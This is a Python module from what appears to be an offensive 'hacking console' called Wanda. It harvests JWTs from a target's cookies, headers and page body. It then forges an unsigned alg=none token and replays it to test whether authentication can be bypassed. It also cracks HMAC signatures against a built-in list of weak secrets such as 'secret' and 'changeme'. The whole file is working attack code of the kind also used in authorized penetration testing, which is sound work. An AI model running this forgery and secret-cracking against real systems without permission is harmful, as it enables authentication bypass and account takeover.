# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/web_jwt.py — REPLACE. Auto-expands from findings.
import urllib.parse
import re
import json
import base64
import hmac
import hashlib
import time
from core.colors import C, module, info, found, warn, err, success, divider
from core.http import get_client

MODULE_INFO = {
    "name": "web_jwt",
    "category": "web",
    "description": "JWT checks — none-alg, weak secret, auto-expands from findings",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "TARGET": None,
    "WEAK_SECRETS": "secret,password,admin,changeme,jwt-secret,supersecret,mysecret,test,secret123",
    "EXPAND": "yes",
}
REQUIRED = ["TARGET"]

JWT_RE = re.compile(r"eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]*")


def _b64dec(s):
    pad = s + "=" * ((4 - len(s) % 4) % 4)
    return base64.urlsafe_b64decode(pad.encode())


def _b64enc(data):
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def _parse(token):
    parts = token.split(".")
    if len(parts) != 3:
        return None
    try:
        return {"header": json.loads(_b64dec(parts[0])),
                "payload": json.loads(_b64dec(parts[1])), "raw": token}
    except Exception:
        return None


def _none_jwt(token):
    parts = token.split(".")
    try:
        hdr = json.loads(_b64dec(parts[0]))
        hdr["alg"] = "none"
        return f"{_b64enc(json.dumps(hdr).encode())}.{parts[1]}."
    except Exception:
        return None


def _hmac(header, payload, secret):
    sig = hmac.new(secret.encode(), f"{header}.{payload}".encode(), hashlib.sha256).digest()
    return _b64enc(sig)


def _scan_url(client, url, weak_secrets, findings):
    hits = 0
    r = client.get(url)
    if not r.ok:
        return 0
    tokens = set()
    for name, val in client.cookies_dict().items():
        m = JWT_RE.search(val)
        if m:
            tokens.add(m.group(0))
    for k, v in r.headers.items():
        m = JWT_RE.search(v)
        if m:
            tokens.add(m.group(0))
    for m in JWT_RE.finditer(r.body or ""):
        tokens.add(m.group(0))
    if not tokens:
        return 0
    info(f"  found {len(tokens)} token(s) at {url}")
    for token in tokens:
        p = _parse(token)
        if not p:
            continue
        hdr = p["header"]
        pl = p["payload"]
        info(f"  header: {json.dumps(hdr)}")
        if hdr.get("alg", "").lower() == "none":
            found(f"  JWT alg=none @ {url}")
            hits += 1
            if findings:
                findings.add_vuln({"type": "jwt_none_algo", "url": url,
                                   "detail": "alg=none"}, severity="HIGH")
        # test none acceptance
        nj = _none_jwt(token)
        if nj:
            r2 = client.get(url, headers={"Authorization": f"Bearer {nj}",
                                          "Cookie": f"token={nj}"})
            if r2.ok and "invalid" not in (r2.body or "").lower():
                found(f"  none-alg ACCEPTED @ {url}")
                hits += 1
                if findings:
                    findings.add_vuln({"type": "jwt_none_accepted", "url": url,
                                       "detail": "none-alg accepted"}, severity="CRITICAL")
        # weak secret
        if hdr.get("alg", "").upper().startswith("HS"):
            parts = token.split(".")
            for s in weak_secrets:
                if _hmac(parts[0], parts[1], s) == parts[2]:
                    found(f"  weak secret {s!r} @ {url}")
                    hits += 1
                    if findings:
                        findings.add_vuln({"type": "jwt_weak_secret", "url": url,
                                           "detail": f"secret={s!r}"}, severity="CRITICAL")
                    break
    return hits


def run(options, findings=None):
    given = options["TARGET"].strip()
    weak = [s.strip() for s in options["WEAK_SECRETS"].split(",") if s.strip()]
    expand = options.get("EXPAND", "yes").lower() == "yes"
    client = get_client(findings.workspace if findings else "default")
    module("JWT CHECKS")
    info(f"Input: {given}")

    if expand and findings:
        targets = findings.expand_targets(given, mode="urls")[:20]
        info(f"findings expansion: {len(targets)} URL(s)")
    else:
        targets = [given]

    divider()
    total = 0
    for i, url in enumerate(targets, 1):
        info(f"[{i}/{len(targets)}] {url}")
        try:
            total += _scan_url(client, url, weak, findings)
        except Exception as e:
            warn(f"  error: {e}")

    divider()
    if total:
        success(f"JWT check — {total} finding(s)")
    else:
        info("JWT check — no issues")